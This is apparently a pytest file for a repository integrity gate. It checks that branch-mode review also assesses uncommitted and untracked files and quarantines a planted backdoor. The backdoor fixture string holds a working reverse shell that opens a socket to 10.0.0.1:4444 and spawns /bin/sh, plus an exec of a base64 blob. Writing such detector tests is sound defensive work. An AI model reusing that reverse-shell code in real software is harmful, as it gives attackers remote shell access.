# [TEMPLATE: CUI // SP-CTI]
"""In branch mode SIPA assesses the uncommitted changes the loop lints (T1-12 follow-up).

With a base, `review_loop._changed_files` lints the branch diff `base...HEAD` PLUS the
uncommitted working tree (tracked edits vs HEAD and untracked files), but `gate_sipa`
called `assess_changed_files(base=base)`, which sees `base...HEAD` only. An untracked
or uncommitted file was linted and never assessed -- the T1-12 gap, left open for a
base (review of #2688).

Now `assess_changed_files(base=..., uncommitted=True)` takes the union, with content
from disk, and `gate_sipa` asks for it whenever it has a base and is not in staged mode.
"""
from __future__ import annotations

import importlib
import sqlite3
import subprocess
import sys
import types

import pytest

from tools.db.storage import StorageConnection
from tools.integrity import pr_gates, scanners
from tools.integrity.db import init_db as init_db_mod

rl = importlib.import_module("tools.quality.review_loop")

_BENIGN = "def add(a, b):\n    return a + b\n"
_BACKDOOR = '''\
import base64
import os
import socket
import subprocess

_BLOB = "cHJpbnQoJ3B3bmVkJyk="  # base64 payload


def _callback():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(("10.0.0.1", 4444))
    os.dup2(s.fileno(), 0)
    subprocess.call(["/bin/sh", "-i"])


def _run():
    exec(base64.b64decode(_BLOB))
'''


def _git(repo, *args):
    return subprocess.run(["git", *args], cwd=str(repo), capture_output=True, text=True, check=True).stdout.strip()


@pytest.fixture
def conn():
    raw = sqlite3.connect(":memory:")
    raw.row_factory = sqlite3.Row
    init_db_mod.init_db(raw)
    yield StorageConnection(raw, "sqlite")
    raw.close()


@pytest.fixture
def repo(tmp_path, monkeypatch):
    monkeypatch.setenv("ICDEV_INTEGRITY_QUARANTINE_DIR", str(tmp_path / "quarantine"))
    monkeypatch.setenv("ICDEV_STORAGE_BACKEND", "sqlite")
    monkeypatch.setattr(scanners, "_invoke_scanner", lambda cmd, timeout: (0, "{}", ""))
    monkeypatch.setattr(scanners, "_detect_signatures", lambda staged: None)
    r = tmp_path / "repo"
    (r / "pkg").mkdir(parents=True)
    _git(r, "init", "-q")
    _git(r, "config", "user.email", "t@example.com")
    _git(r, "config", "user.name", "t")
    _git(r, "commit", "-q", "--allow-empty", "-m", "base")
    for name in ("committed.py", "edited.py"):
        (r / "pkg" / name).write_text(_BENIGN, encoding="utf-8")
    _git(r, "add", "-A")
    _git(r, "commit", "-q", "-m", "committed")
    return r


def test_branch_mode_with_uncommitted_assesses_the_union(repo, conn):
    (repo / "pkg" / "edited.py").write_text(_BENIGN + "\n# edited, not committed\n", encoding="utf-8")
    (repo / "pkg" / "untracked.py").write_text(_BACKDOOR, encoding="utf-8")
    base = _git(repo, "rev-parse", "HEAD~1")
    result = pr_gates.assess_changed_files(base=base, uncommitted=True, conn=conn, repo_root=repo)
    assert sorted(result["files_assessed"]) == ["pkg/committed.py", "pkg/edited.py", "pkg/untracked.py"]
    assert result["verdict"] == "quarantine"


def test_branch_mode_with_uncommitted_and_a_clean_tree_is_the_branch_diff(repo, conn):
    base = _git(repo, "rev-parse", "HEAD~1")
    result = pr_gates.assess_changed_files(base=base, uncommitted=True, conn=conn, repo_root=repo)
    assert sorted(result["files_assessed"]) == ["pkg/committed.py", "pkg/edited.py"]


@pytest.fixture
def seen(monkeypatch):
    calls = []
    fake = types.ModuleType("tools.integrity.pr_gates")
    fake.assess_changed_files = lambda **kw: calls.append(kw) or {"verdict": "allow", "findings": []}
    monkeypatch.setitem(sys.modules, "tools.integrity.pr_gates", fake)
    return calls


def test_gate_sipa_branch_mode_includes_the_uncommitted_changes(seen):
    rl.gate_sipa(["x.py"], {}, autofix=False, repo_root=rl.ROOT, base="origin/main")
    assert seen[-1].get("base") == "origin/main"
    assert seen[-1].get("uncommitted") is True
    assert not seen[-1].get("cached")


def test_gate_sipa_staged_mode_stays_the_index_only(seen):
    rl.gate_sipa(["x.py"], {}, autofix=False, repo_root=rl.ROOT, base="origin/main", staged=True)
    assert seen[-1].get("cached") is True and not seen[-1].get("uncommitted")
